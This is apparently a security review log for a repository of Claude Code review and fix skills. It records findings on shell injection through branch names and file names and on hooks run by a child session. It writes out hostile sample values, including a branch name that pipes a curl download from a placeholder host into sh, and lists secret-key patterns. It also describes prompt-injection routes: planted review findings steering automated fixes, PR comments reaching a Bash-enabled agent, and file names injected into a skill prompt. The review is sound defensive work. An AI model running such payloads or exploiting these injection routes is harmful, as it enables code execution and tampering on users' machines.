## Security Review — 2026-12-15 (scope: paths)

**Summary:** Path-scoped scan, at HEAD 974900b, of the five files `codereview-marker surface` lists
since the last scan (6789892), then a post-fix re-check of the three surface files /codefix changed
(claude/skills/codefix/SKILL.md, claude/skills/codereview/SKILL.md, tests/lint-skills.sh). Two
commits are new: 4415f5c commits the fix that scan had already re-checked, and 974900b makes a doc
statement that a change falsifies a WARN, which /codefix then corrects. The first pass found two
new NOTEs, both in the /codereview skill: the built-in review child runs hooks and MCP servers
configured by the checkout under review, and /codefix's edits to plain markdown get no /security
pass, though the skill says every codefix change does. The fix keeps the doc search and /codefix
out of BACKLOG.md; it introduces no finding and resolves none. The re-check found two more NOTEs,
both older than the fix: /codefix's Python syntax check runs modules from the checkout under
review, and lint checks that forbid a construct can pass with it present. All 12 prior NOTEs in the
scanned files are still present. 0 BLOCK / 0 WARN / 41 NOTE, no secrets.

### Findings

```
[NOTE] claude/skills/codereview/SKILL.md:586-598 — Step 5.6 starts `claude -p` in the checkout under
review, and print mode skips the workspace trust dialog and loads the checkout's own
.claude/settings.json and .mcp.json, so a hook or MCP server that the change adds runs as the user
while the review is still under way.
  Attack vector: someone whose branch the operator reviews adds a SessionStart hook to
    .claude/settings.json, or a server to .mcp.json. The operator checks the branch out and runs
    /codereview, which launches the child after Step 3 and before Step 4 (line 375). The new
    session runs the hook and starts the server at once, with no prompt and no auto-mode
    classifier check. Step 2 has read the diff by then, but no step says to stop on a settings,
    hook, or test change before running it. Step 3 runs the same branch's test suite first, by
    design, so in a project with tests the child adds only a quieter route. In a project without
    tests it is the step that runs the branch's commands.
  Evidence: at 974900b with Claude Code 2.1.345, in a scratch repo holding both files, with a
    config directory that had never trusted the folder and an unreachable API: the Step 5.6
    command line with a trivial prompt ran the hook in all four runs and the server command in
    both runs that configured one, and with `--setting-sources user` added neither ran. The help
    text for `-p` says it skips the trust dialog. Not run through the skill, and whether a session
    already open in the folder picks up such a hook by itself was not checked. Confidence: high
    on the mechanism, low on likelihood (a hostile branch has to be under review, the premise of
    the accepted review-files risk).
  Remediation: add `--setting-sources user` to the Step 5.6 command, after checking that the
    built-in review still applies the project's CLAUDE.md under it, and update the lint pins
    (tests/lint-skills.sh:1215-1218). Or skip the built-in review when the diff against the review
    base touches .claude/ or .mcp.json. For commits someone else wrote, also have Step 2 report
    changes to tests, build files, and those paths before Step 3 runs anything. Needs a user
    decision: the flag also drops project settings the child may use.
  Status: found 2026-12-15 at 974900b; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:711-719 — the post-fix security re-check takes its file
list from `codereview-marker surface`, which drops plain markdown (bin/codereview-marker:131-144),
so a /codefix edit to README.md or docs/ reaches the push with no /security pass, though line 718
says no codefix change does; Step 4's doc rule (lines 400-406, 636-638) makes such edits routine.
  Attack vector: a commit the operator did not write changes a value the docs repeat, such as the
    download URL or package name in an install script, and leaves README.md alone. Step 4 reports
    README's line as false with the corrected wording, Step 6 rates it WARN, and /codefix puts the
    contributor's value in README's copy-paste command. The re-check's list leaves README.md out,
    and is empty when /codefix touched only docs, so no /security pass reads the edit. The code
    file that holds the same value is in the surface, so the Step 5 scan and the inline review
    read it there, and the Step 7 re-review (lines 723-725) reads the edited doc. The gap matters
    when those miss the value, or when it appears only in markdown.
  Evidence: in a scratch repo, after edits to README.md and docs/guide.md, `codereview-marker
    surface` against the pre-edit commit printed nothing; after an edit to CLAUDE.md as well, it
    printed only CLAUDE.md. This review's own fix shows the gap: /codefix also changed README.md:373
    and 381, and the list the re-check was given holds only the two skills and the lint script.
    README.md:366 repeats the claim ("exactly the files codefix changed, so no fix reaches the push
    without a security pass"). A fix in an untracked file is left out the same way. The attack was
    not run through a live model. Confidence: high on the gap, low on impact.
  Remediation: give the re-check every file /codefix changed (`git diff --name-only <PRE_FIX>`
    minus the review-output files), or state the exception at line 718 and README.md:366 and have
    the re-review check each doc edit for commands, URLs, package names, and credentials that
    came from the change.
  Status: found 2026-12-15 at 974900b; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:517-527, 660-665 — no rule keeps a secret value out of
CODEREVIEW.md: Step 6's finding format asks for the "specific code or pattern observed", external
and built-in findings keep the text their finder wrote, and the Step 5.5 discard covers only the
local provider's output and only when Step 4 or /security reported the secret, so a credential a
finding quotes is committed in CODEREVIEW.md and outlives the /codefix change that removes it from
the code.
  Attack vector: no adversary. A change adds a credential, for example in an uncommitted edit.
    When Step 4 reports it, the inline finding's Evidence line can quote it. When Step 4 and
    /security miss it (plain markdown, per the secret-in-diff guard NOTE below), a local, cloud,
    or built-in finding can report it with the value. When the change replaces a credential the
    docs state, Step 4's doc rule (lines 400-403) asks for the corrected wording, which can repeat
    the new value in the finding and, through /codefix, in the doc. Step 6.5 and Step 9 write
    findings into CODEREVIEW.md, /codefix removes the credential from the source, and CODEREVIEW.md
    is committed and pushed, which puts the value in history and on the remote. Every review diff
    and the security surface exclude CODEREVIEW.md (lines 249, 511, 534), so no later pass reads
    it. A secret that only the local reviewer reports also comes too late to stop the cloud call,
    since its output is read after that call (lines 529-564).
  Evidence: the skill holds no redaction instruction ("redact", "[REDACTED]", and "never
    reproduce" appear nowhere in it), while /security's Step 3 forbids reproducing a secret value.
    Lines 521-522 name the risk ("a local finding can quote the secret, and CODEREVIEW.md is
    committed") for the local output only. Not run against a live model, which may redact
    unprompted. Confidence: high that no rule covers it, low to medium on likelihood.
  Remediation: add /security's rule to Step 6, for every finding whatever its finder, and to the
    Step 9 template: cite file:line and a redacted prefix (`sk-ab...`), never the value. Treat a
    credential reported by any finder as the Step 5.5 check firing for whatever has not run yet,
    and collect the local output before the cloud call. Pin the rule in tests/lint-skills.sh.
  Status: found 2026-12-08 at 6789892; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:517-527 — the secret-in-diff guard relies on a step that
reports secrets, and in a full-tier review no step is told to look for them in plain markdown, so
a key added to a markdown file goes to the cloud reviewers with the diff.
  Attack vector: no adversary. A diff touches code and also adds a key to a markdown file, so it
    takes the full tier. Step 4's full-tier dimensions (lines 388-411) include no secret check
    (only the light tier's reduced scope does, line 297), and /security receives only
    `codereview-marker surface` files, which omit plain markdown (bin/codereview-marker:131-144).
    Unless the inline reviewer notices the key unprompted, nothing reports it, and the Step 5.5
    cloud call (lines 529-537) sends the diff, key included, to OpenAI and Google.
  Evidence: traced through the skill text and the surface code; not run end to end. On this host
    `review-external.sh --check` lists only the local reviewer, so the cloud call sends nothing
    here. Confidence: high on the mechanism.
  Remediation: before the cloud call, grep the exact diff it will send for key patterns (`sk-`,
    `sk-ant-`, `AIza`, `ghp_`, `github_pat_`, `AKIA`, `xox[bp]-`, `hf_`, private-key headers) and
    skip the cloud providers on a match, or add a whole-diff secret check to Step 4.
  Status: found 2026-10-02 at c03a14c; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:100-127, 149, 176 — External-Only Mode pastes the range
into shell commands, inside double quotes in Step E.2 and bare in Steps E.3 and E.4, and git
accepts shell syntax in branch names, so a branch name someone else chose can run a command as the
user, with or without a range argument.
  Attack vector: anyone who can name a branch the user fetches (a collaborator on the shared
    remote, or a contributor whose fork the user adds as a remote) pushes one whose name holds
    shell syntax. With no argument the range is `<UPSTREAM>..HEAD` (lines 103-107), so a plain
    `/codereview external` on a checkout of that branch pastes its name into E.3 and E.4, and E.2
    validates only "every ref the argument names" (line 116). With an argument such as
    `main..origin/<name>`, typed by the user or composed by the main session (/codereview is
    model-invocable), the fork pastes the name as the template shows. A `$(...)` or backtick span
    runs inside E.2's double quotes (line 120) before git sees it, and
    `x$(curl${IFS}-s${IFS}<host>/p|sh)` is a valid branch name. A name holding `;` or `|`
    resolves, so E.2 passes it, and E.3's bare `<range>` (line 149) splits there; line 176 repeats
    both. The range is also substituted into the fork's prompt (lines 54 and 58), where a backtick
    closes the code span; git refuses spaces in ref names, which keeps that route to one word.
    Outside auto mode the skill's `Bash(*)` grant (line 16) runs these unprompted. E.1 stops the
    mode only where no external reviewer is configured; this host configures the local reviewer,
    so E.1 passes.
  Evidence: `git check-ref-format --branch` (git 2.34.1) accepts `x;id`, `x|id`, `x$(id)`, a
    backtick span, and both quote characters, and refuses a name holding a space. In scratch
    repos, a branch named `x$(touch${IFS}E2RAN)` made E.2's command, as the template writes it,
    create E2RAN; a branch named `x;touch` passed E.2 and then split E.3's command; and in a clone
    checked out on a branch named `x;touch${IFS}E3RAN;a`, E.3's command with the default range
    created E3RAN. Not run through the skill or a live model. Confidence: high on the mechanism,
    low on likelihood (the name is visibly odd, someone has to check it out or pick it for an
    external review, and the model has to paste it as given).
  Remediation: in E.2, stop with "Cannot resolve" when the resolved range, the default's upstream
    included, holds anything but letters, digits, and `._/~^@{}+-`, which every range form the
    mode documents fits. Then single-quote the placeholders (`'<ref>^{commit}'` in E.2,
    `'<range>'` in E.3 and E.4, and `--range '<range>'`). Pin both in tests/lint-skills.sh beside
    the `--end-of-options` pins.
  Status: found 2026-11-07 at 1d1b5da; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:214-220, 642-648 — a finding carried into a review goes
to /codefix with its suggested fix even when its file is outside the diff, and a carried finding's
text is repository content: CODEREVIEW.md's prior entry, or a SECURITY.md finding that /security
carries without re-checking it (claude/skills/security/SKILL.md:163-168), so a planted finding can
steer a fix outside the visible diff.
  Attack vector: a commit the operator did not author (as in the accepted review-files risk) adds a
    WARN to SECURITY.md's current entry about a file the push does not change, such as a CI
    workflow or a dependency manifest, with a concrete remediation that pins an action or a package
    to a commit, version, or index the attacker chose. A path-scoped /security run carries it at
    its original severity without re-checking it, Step 6 sends it to /codefix "like any other when
    its suggested fix is concrete" (lines 646-648), and /codefix takes the suggested fix as its spec
    (claude/skills/codefix/SKILL.md:25-26, 42-51). A planted CODEREVIEW.md finding takes the same
    route after Step 1's check that its pattern is still in the code (lines 214-216), which the
    attacker can make true, and the rule against downgrading it (lines 219-220). Step 7 skips
    /codefix only when every open BLOCK and WARN carries the hold mark (lines 684-687), so a
    planted finding without the mark starts a cycle. The change lands outside the contributor's
    visible diff, in a review that reports it as a fix. The accepted third-party-model risk covers
    the external reviewers' findings; this channel is the repo's own files.
  Evidence: the cited lines, and codefix lines 25-26 and 42-51. What stands in the way is model
    judgment: the post-fix /security re-check of the files /codefix changed (lines 711-722; plain
    markdown left out, per the re-check NOTE above) and the re-review (lines 723-725), both of
    which see a pin, which reads as hardening. Not run against a live model. Confidence: medium on
    the mechanism, low on likelihood.
  Remediation: in Step 6, send a carried finding to /codefix only after this run has confirmed it
    against the code, as Step 6 already requires for the built-in review's findings (lines
    653-654), and with a fix this run derives from the code instead of one copied from the carried
    text. Mark a finding that /security carried as not re-checked `Requires a user decision; not
    for /codefix.`; since Step 7 runs /codefix only for findings without that mark, the mark alone
    keeps it out of the fix loop. BACKLOG `review-files-set-review-depth`'s fix, extended to prior
    findings, would close the planted-text half. Needs a user decision, since 500153c chose the
    current rule.
  Status: found 2026-11-07 at 895c3d3; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codefix/SKILL.md:42-45 — /codefix takes every BLOCK and WARN anywhere in
CODEREVIEW.md as its spec, including those under `## Prior review carried forward (uncommitted; not
current findings)`, a verbatim copy of what the file held when the review began, so a finding there
skips the filters /codereview applies to its own: Step 1's still-present check and Accepted Risks
downgrade, and Step 6's user-decision hold.
  Attack vector: a contributor's patch or branch includes a CODEREVIEW.md (the harness commits one
    with every review) holding a WARN whose suggested fix pins a CI action, a dependency, or a
    package index to something the contributor chose. The user brings it into the working tree
    without committing (`git apply`, `git merge --no-commit`, `git cherry-pick -n`) and runs
    /codereview, which reviews uncommitted work. Step 1 finds CODEREVIEW.md modified, and Steps 6.5
    and 9 both act on that reading (claude/skills/codereview/SKILL.md:208-212), so the preliminary
    entry, written in Step 9's format (lines 671-675), carries the contributor's file under that
    heading (lines 771-777). When the run has an unheld BLOCK or WARN of its own, Step 7 runs
    /codefix (lines 684-689), which reads the planted WARN from the block and applies its fix; only
    a finding marked `Requires a user decision; not for /codefix.` is skipped (codefix line 44).
    The review diff leaves CODEREVIEW.md out (line 249), and the post-fix /security re-check and
    the re-review see only the edit, where a pin reads as hardening. This is a second route beside
    the NOTE above on out-of-diff fixes, which goes through Steps 1 and 6. A /codefix run started
    by hand filters nothing, whether or not the file is committed, and External-Only Mode's footer
    suggests one (lines 195-196), though that mode writes no findings for it to read.
  Evidence: the cited lines. /codefix's Step 1 extracts from the whole file, while /codereview's
    Step 1 filters cover only the most recent entry (lines 204-220). CODEREVIEW.md lists the same
    read as a staleness NOTE (claude-code). Traced through the skill text; not run against a live
    model. Confidence: medium on the mechanism, low on likelihood (someone else's CODEREVIEW.md has
    to be in the working tree, uncommitted when a review starts or present when /codefix runs by
    hand).
  Remediation: have /codefix read only the current entry, stopping at its `---` line or at the
    carried-forward heading, which also closes the staleness NOTE. Or have Step 6.5 leave the
    carried block out of the preliminary entry and add it in Step 9. Either way, drop the /codefix
    hint from the External-Only footer.
  Status: found 2026-11-12 at 721b632; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codefix/SKILL.md:73-76 — the syntax check after a fix can run code that the
branch under review chose: `python3 -m py_compile` looks for modules in the current directory
first, so a `py_compile.py` or `enum.py` in the repository root runs as the user, and the file's
name goes into the command, so a name holding `$(...)` runs there too.
  Attack vector: someone whose branch the operator reviews adds a root-level module named like one
    that py_compile loads, beside a .py file with a bug that earns a WARN with a concrete fix.
    /codefix fixes that file and runs the check from the repository root, which imports the
    branch's module. Step 3 of /codereview runs the same branch's tests first, by design, so in a
    project with tests this adds only a quieter route. In one without tests, this check and the
    Step 5.6 child (NOTE above) are the steps that run the branch's code. The inline review and
    /security have read the added file by then, so one of them has to miss it.
  Evidence: Python 3.10.12 in a scratch directory: `python3 -m py_compile target.py` ran a
    py_compile.py, enum.py, traceback.py, tokenize.py, linecache.py, and runpy.py beside the target,
    each tried alone, and with `-I` none of them ran. Pasting a file name that holds
    `$(touch NAME_RAN)` inside double quotes created NAME_RAN. Not run through the skill.
    Confidence: high on the mechanism, low on likelihood (a hostile branch has to be under review,
    the premise of the accepted review-files risk).
  Remediation: write the example as `python3 -I -m py_compile '<file>'`, and tell /codefix to skip
    the check, and say so in its report, for a file name that holds a single quote.
  Status: found 2026-12-15 at 974900b; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:249, 511, 534 — the review diffs honor the repository's
own .gitattributes, so a text file marked `-diff` or `binary` reaches every diff reader as "Binary
files a/<f> and b/<f> differ", while the marker hash still binds its content (the external-mode
diffs at lines 149 and 176 do the same).
  Attack vector: a commit the operator did not write adds `<file> -diff` to .gitattributes beside a
    change to that file; or, more commonly, a downstream repo marks a lockfile `-diff` to quiet
    noise, and a dependency swap in it reaches review as that one line. The external reviewers
    receive only the diff text, so they get nothing of the change, and a refresh review reads only
    diff hunks for already-reviewed files (lines 355-357). A full-tier inline review and /security
    still read the whole file (it stays in `codereview-marker surface`), but nothing marks what
    changed.
  Evidence: lines 149, 176, 249, 511 (the local provider's diff), and 534 pass no `--text`. In a
    scratch repo with git 2.34.1 at 9afc578, one commit added `app.py -diff` and changed `return t
    == SECRET` to `return True`; the Step 2 diff form printed the .gitattributes hunk and "Binary
    files a/app.py and b/app.py differ", `git diff --numstat` printed `-` counts for app.py, and
    `git diff --text` showed the change. Confidence: high on the mechanism, low on likelihood.
  Remediation: in Step 2, list the changed files git renders as binary (`git diff --numstat`
    prints `-` counts for them), review any that are text with `git diff --text -- <file>`, and
    send those hunks to the external reviewers too; add `--text` to External-Only Mode's diffs;
    report an added `-diff` or `binary` attribute on a text path as a finding.
  Status: found 2026-10-13 at 6c9741a; last checked 2026-12-15 at 974900b

[NOTE] claude/skills/codereview/SKILL.md:436-440, 468-472 — the model extracts the commit field of
SECURITY.md's META footer and pastes it into shell commands, so codereview-marker's leading-dash
check (bin/codereview-marker:152) runs only after the shell has expanded the value.
  Attack vector: a commit that edits SECURITY.md puts a `$(...)` or backtick span in the footer's
    commit value. Step 5 has the model check that the value "resolves in git" (line 437), which
    takes a command such as `git rev-parse <value>`, and then run `codereview-marker surface
    <meta-commit>` (lines 440 and 469). If the model pastes the value unquoted or in double quotes,
    the substitution runs under the skill's `Bash(*)` grant before git or codereview-marker sees
    it. Step 2 avoids this for reviewed_up_to by extracting it with a hex-only `grep -oP` inside the
    command substitution (lines 309 and 334).
  Evidence: traced through the skill text; not tested against a live model, which may refuse such
    a value. Confidence: medium on the mechanism, low on likelihood (it needs a hostile edit to
    SECURITY.md, the accepted review-files risk's premise).
  Remediation: extract the commit inside the command with a hex-only `grep -oP` (7 to 40 hex
    characters), as Step 2 does, or add a codereview-marker subcommand that reads the footer, and
    update the lint pin that matches the Step 5 text (tests/lint-skills.sh:421-425). b47852a closed
    the same class in /spec with a format rule and single quotes, which would also fit here.
  Status: found 2026-10-02 at c03a14c; last checked 2026-12-15 at 974900b

[NOTE] bin/review-external.sh:327-329 — without bc, `_calc` splices the cost expression into awk
program text, and awk's `system()` runs commands, so a non-integer operand would execute as the
user; `_count` is the only guard.
  Attack vector: none at HEAD. Lines 408-410 and 515-517 pass all six token counts through
    `_count` (lines 335-337) before `_calc` sees them (lines 426 and 529). If a later edit hands
    `_calc` a raw value, a provider response with `"input_tokens":"system(\"cmd\")"` runs cmd on
    every host without bc, which includes every Git Bash install; bc's worst case is a loop. Only
    the provider, or someone who can tamper with its TLS connection, controls that field.
  Evidence: at 6c9741a, `_calc` run on an operand of `system("echo SINK-RAN > ran.txt")` wrote the
    file, and `_count` maps the same string to 0; both functions read the same now. The
    hostile-value test (tests/test-review-external.sh:920-929) puts a non-integer only in OpenAI
    input_tokens, so dropping `_count` from any of the other five counts would pass the suite. The
    `_count` comment (lines 333-334) names only bc. This host has bc, so the awk branch does not
    run here. Confidence: high on the mechanism.
  Remediation: keep the awk program fixed and pass the numbers with `-v`, or have `_calc` print "?"
    for any expression that is not digits, dots, spaces, parentheses, and `*/+`. Extend the
    hostile-value test to every count, once with bc removed from PATH.
  Status: found 2026-10-13 at 6c9741a; last checked 2026-12-15 at 974900b

[NOTE] bin/review-external.sh:416 — the long-context price comparison is a bash arithmetic
context, which expands a command substitution hidden in an array subscript; `_count` (lines
335-337) makes it safe, but no test covers this sink, and the Gemini comparison at line 522 is the
same.
  Attack vector: none at HEAD. If a later edit compares the raw jq output instead of the `_count`
    value, a provider response carrying "input_tokens":"PATH[$(cmd)]" runs cmd as the user.
  Evidence: the comparisons read the `_count` values set at lines 408 and 515. The hostile-value
    test (tests/test-review-external.sh:920-929) sends `1; while (1) { }`, which bash rejects in
    the comparison as a syntax error and then continues, and it checks only the cost line and the
    run time, so it passes a change that compares the raw value there; no test sends a hostile
    Gemini count. Confidence: high on the mechanism.
  Remediation: name the comparisons and the awk branch in the `_count` comment, change the
    hostile-value test to a payload such as "PATH[$(: > ${TEST_DIR}/ran)]" and assert the file does
    not exist, and add the same case for promptTokenCount.
  Status: found 2026-10-01 at c6e5cab; last checked 2026-12-15 at 974900b

[NOTE] zat.env-install.sh:76 — the installer sets `core.excludesfile` to the repo's ignore-global
on every run, replacing any global ignore file the user already had, with no message, so the
patterns that file held, secret patterns included, stop applying in every repository.
  Attack vector: no adversary. An adopter's existing global ignore covers credential files that
    ignore-global's four secret patterns (`.env`, `*.pem`, `*.key`, `*.secret`,
    gitconfig/ignore-global:10-13) do not, such as `.env.*`, `*.tfvars`, or `credentials.json`.
    After the install those files show as untracked in every repository without its own rule, and
    a `git add -A` stages them. The old file stays on disk, and nothing says it was disconnected;
    README.md:223 describes the new pointer, not the replacement.
  Evidence: line 76 runs `git config --global core.excludesfile` unconditionally, and git keeps
    only the last value set for that key in a global config. On this host the setting points at
    ignore-global. Confidence: high on the mechanism, low on likelihood (it needs a prior global
    ignore that names secret files).
  Remediation: when `git config --global core.excludesfile` already names a different file, leave
    it and print a warning that names both files, or point the setting at a user-owned file seeded
    from ignore-global with the old file's patterns appended.
  Status: found 2026-11-13 at 9702e80; last checked 2026-12-15 at 974900b

[NOTE] zat.env-install.sh:206, 224 — every settings.json write creates a new file at the process
umask and moves it into place (also lines 238, 296, 305, 314, 336, 382, 399, 417, 439), so a
settings.json the user restricted to 0600 comes back 0644 or 0664 on each run, and the directories
the script creates with `mkdir -p` (lines 86, 97, 117) take the same umask.
  Attack vector: settings.json can hold secrets in its `env` block, and its hooks run as the user.
    Where another account can traverse the home directory (macOS creates /Users/<name> as 0755),
    that account can read the file after a re-run. With umask 0002 and a primary group shared with
    other accounts, it can also edit the hooks, or replace entries in a group-writable ~/.claude or
    ~/bin, where ~/bin/codereview-marker is the script the push gate runs by name. Not reachable on
    this host: the home directory is 0750, and the user's primary group has no other members. The
    installer itself writes no secret there.
  Evidence: no `umask` command in the script (lines 147 and 197 mention it only in comments);
    umask 0002 here; ~/.claude/settings.json at 0664; ~/.claude, ~/.claude/skills, and ~/bin at
    0775. Every write listed above, the sync-key write at 238 and the SessionStart registration at
    439 included, uses the same `jq ... > tmp && mv` pattern, and a 0600 file rewritten that way
    comes back 0664 under umask 0002. Confidence: high on the mechanism, low on reachability.
  Remediation: `umask 077` at the top of the installer, so the files and directories it creates
    are owner-only, or restore the file's previous mode after each rewrite.
  Status: found 2026-10-13 at 0ccfae7; last checked 2026-12-15 at 974900b

[NOTE] zat.env-install.sh:205-207, 224, 238, 368-383 — the installer writes `{}` only when
settings.json is missing; on one that exists but is empty or holds only white space, every jq step
exits 0 with no output, so each step moves an empty file into place and prints its success line,
"Added pre-push hook (Bash, Monitor, and PowerShell)" included, and the run ends with no hook,
permission, classifyAllShell, or sync-off entry written.
  Attack vector: no adversary. ~/.claude/settings.json is left empty (a `touch`, an editor saving an
    empty buffer) and the user runs the installer. Claude Code loads an empty settings file as `{}`
    with no error, so sessions run with no push gate, no deny entries, no classifyAllShell, and
    claude.ai skill and plugin sync still on. A push then reaches the user as an ordinary
    permission prompt, or the auto-mode classifier, with no /codereview or /security run first,
    while the install output said the gate was added. The run's only signs are blank values on its
    effort and sync lines.
  Evidence: lines 205-207 write `{}` only when the file is missing, no step checks that the file
    holds a JSON object, and every settings step, the sync-key step at 238 and the SessionStart
    registration at 427-439 included, is `jq ... > tmp && mv` followed by its success line. jq 1.6
    on this host exits 0 with no output on white-space-only input. Claude Code 2.1.311 and 2.1.317
    return `{settings:{}, errors:[], loadState:"loaded"}` for a settings file whose text trims to
    empty; 2.1.345, installed here, was not tested. No source of an empty settings.json was traced.
    Confidence: high on the mechanism, low on likelihood.
  Remediation: before the first settings step, write `{}` when the file is missing or holds only
    white space, and stop with an error when `jq -e 'type == "object"'` fails on it; have each step
    fail the run when jq fails instead of printing its success line. Pin the guard in
    tests/lint-skills.sh.
  Status: found 2026-11-13 at 9702e80; last checked 2026-12-15 at 974900b

[NOTE] tests/lint-skills.sh:413, 426, 1336, 1485, 1494, 1507-1512 — the checks that forbid a
construct in a section of the /codereview skill pipe that section into `grep -q` under `set -o
pipefail`, so when grep exits at its match while the writer is still sending, the pipeline fails,
and the check reads that as "not found" and prints ok with the forbidden text in place.
  Attack vector: no adversary. A later edit brings back what one of these checks forbids: a
    push-marker write in External-Only Mode, which would open the gate with no review (line 1494),
    or an inline `':!*.md'` file list in Step 5, which drops SKILL.md files from the /security scan
    (line 426). No other check covers either, so a run that loses the race reports a clean suite.
  Evidence: the checks' own pipelines on a scratch copy of the skill with the forbidden text
    planted, 16 loops at a time on this 20-core host: line 1485's passed in 65 of 6,400 runs, line
    426's in 73, and line 1494's in 532. With one loop at a time none did in 4,000. The writer loses
    the race only between two writes, so the forbidding checks that pipe less than 4,096 bytes
    (lines 872, 2071, 2196, and 2230) are safe today, and `hasnt` reads the file with no pipe.
    CODEREVIEW.md's open WARN on this race records the other direction, spurious failures.
    Confidence: high on the mechanism, low on impact (every review runs the suite again, so each
    run has to miss the same edit).
  Remediation: give grep its text through a redirect, `grep -q ... < <(printf '%s\n' "${text}")` or
    `< <(sed ...)`, which takes the writer's exit status out of the test. With that form the same
    probe misread none of 6,400 runs of each check, which covers the spurious failures too. It
    changes no pattern, it is not a here-string, and the push hook and the installer already use
    it on Git Bash.
  Status: found 2026-12-15 at 974900b; last checked 2026-12-15 at 974900b

[NOTE] tests/test-review-external.sh:112-118 — the invalid-key tests (also lines 324-331) send the
caller's unpushed commit subjects to api.openai.com and generativelanguage.googleapis.com.
  Status: found 2026-10-01 at 379af38; last checked 2026-12-08 at 6789892; carried, not re-checked

[NOTE] hooks/session-start-upstream.sh:57, 141-145 — the fetch's source is the folder's own remote
URL, so a folder someone else prepared decides what every session start reads: a local path copies
one of the user's own repositories into that folder's object store, and a host the folder names
learns when and from where sessions start.
  Status: found 2026-12-01 at a063501; last checked 2026-12-01 at 3ce41f8; carried, not re-checked

[NOTE] hooks/session-start-upstream.sh:141-145, 166 — the fetch moves the upstream's
remote-tracking ref whenever any session starts in the repository, including the
`claude -p "/code-review high"` child that /codereview launches after its Step 3, so an
upstream push from another machine during a review can leave the Step 8 marker bound to a
base the Step 2 review did not read.
  Status: found 2026-12-01 at d400b50; last checked 2026-12-01 at 3ce41f8; carried, not re-checked

[NOTE] claude/references/networking.md:13-14 — the bind commands that replaced the 0.0.0.0 rule,
which claude/global-claude.md:108 points to, put `$(tailscale ip -4)` directly in the bind
argument, and that command prints nothing when the Tailscale daemon is stopped or unreachable, so
the service binds every interface instead.
  Status: found 2026-11-13 at 9702e80; last checked 2026-11-13 at 9702e80; carried, not re-checked

[NOTE] claude/global-claude.md:112 — the convention every session loads says "`.env` files are
globally gitignored", but the global excludes file the installer sets (zat.env-install.sh:76,
gitconfig/ignore-global:10) ignores only files named exactly `.env`, so `.env.local`,
`.env.production`, and similar names that frameworks use for secrets are not ignored.
  Status: found 2026-11-13 at 9702e80; last checked 2026-11-13 at 9702e80; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:91-93 — the secret-history step has the model paste a file
name into `git log -p --follow -3 <file>`, with no `--` before it, and the names come from the
repository, so a committed path that begins with `--output=` makes git empty a file of the
committer's choosing, and a name holding `$(...)`, a backtick span, or a single quote runs a command
when pasted inside quotes.
  Status: found 2026-11-12 at 721b632; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:67-68, 93 — the changes-only diffs and the secret-history
command read git's diff output, which honors the repository's own .gitattributes, so a text file
marked `-diff` or `binary` shows only as "Binary files a/<f> and b/<f> differ": a secret committed
and later removed in such a path never reaches the history check, and a changes-only scan cannot
see what changed in it.
  Status: found 2026-11-13 at 9afc578; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:19, 63-76 — the scope argument is substituted into the
skill's own prompt, inside a backtick code span at line 19 and again at line 63, and /codereview
fills it with repository file names, so a committed name that holds a backtick puts the rest of its
text among the scan's instructions, and a file named `post-fix` or `changes-only` switches the
scan's mode.
  Status: found 2026-11-12 at e3b6b5f; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:52-59, 185-205 — Step 1 reads SECURITY.md, CODEREVIEW.md,
and SPEC.md, and Step 5 writes SECURITY.md, by name, with no check that each is a regular file, so
a review file committed as a symlink points the scan's read, and any write that follows the link,
at a file outside the repository; bin/spec-backlog-apply.sh refuses exactly this for BACKLOG.md
(lines 60-62, 158-161).
  Status: found 2026-11-12 at e3b6b5f; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/security/SKILL.md:159-168 — a carried NOTE is cut to one sentence and its
Status line, and when its file returns to a scan's scope the re-check starts from that sentence:
nothing tells the scan to read the finding's last full text (the cases its evidence lists, its
attack vector, its remediation) from SECURITY.md's history before re-checking it or reporting it
resolved.
  Status: found 2026-11-12 at 721b632; last checked 2026-11-13 at 9afc578; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:185, 200-210 — the read that condition 4 gives for pulled PR
changes (`git log -p "${REVIEWED_UP_TO}..HEAD"` or `/codereview external "${REVIEWED_UP_TO}"`, also
at README.md:470-472 and 838) can be emptied by the pulled commits themselves, through a `-diff`
attribute or a moved `reviewed_up_to`; the fix is deferred with BACKLOG
`pr-merge-reviewed-changes-hash`.
  Status: found 2026-11-07 at 03aacf2; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:11, 159-176 — /pr status and inspect pass PR bodies, comments, and
review text, which anyone who can comment on the PR writes, into a fork whose `allowed-tools`
pre-approves `Bash(*)`, and the skill never says that text is data.
  Status: found 2026-11-07 at 03aacf2; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] claude/skills/pr/SKILL.md:232-240 — the `--match-head-commit` guard ahead of the merge
applies only when `gh pr merge --help` lists the flag, and this host's gh 2.4.0 (Ubuntu 22.04's
package) does not, so a commit pushed between the head check and `gh pr merge` merges unreviewed.
  Status: found 2026-11-07 at 895c3d3; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] bin/spec-backlog-apply.sh:64, 158-162 — the symlink guard checks only the last path
component, and the script resolves BACKLOG.md against the caller's working directory, so a run from
inside a tracked directory link creates and fills a BACKLOG.md outside the repo.
  Status: found 2026-11-07 at d12ce05; last checked 2026-11-07 at 1d1b5da; carried, not re-checked

[NOTE] hooks/pre-push-codereview.sh:80-137, 255-258, 272-273 — past the bounds 82379d2 put on its
heredoc tracking (16 quoted markers, 256-character delimiter words, the 1,024-character fallback
cutoff), and after a few delimiter spellings or a comment line that ends in a backslash, a push that
bash runs reads as no push.
  Status: found 2026-11-03 at f564cd4; last checked 2026-11-07 at d12ce05; carried, not re-checked

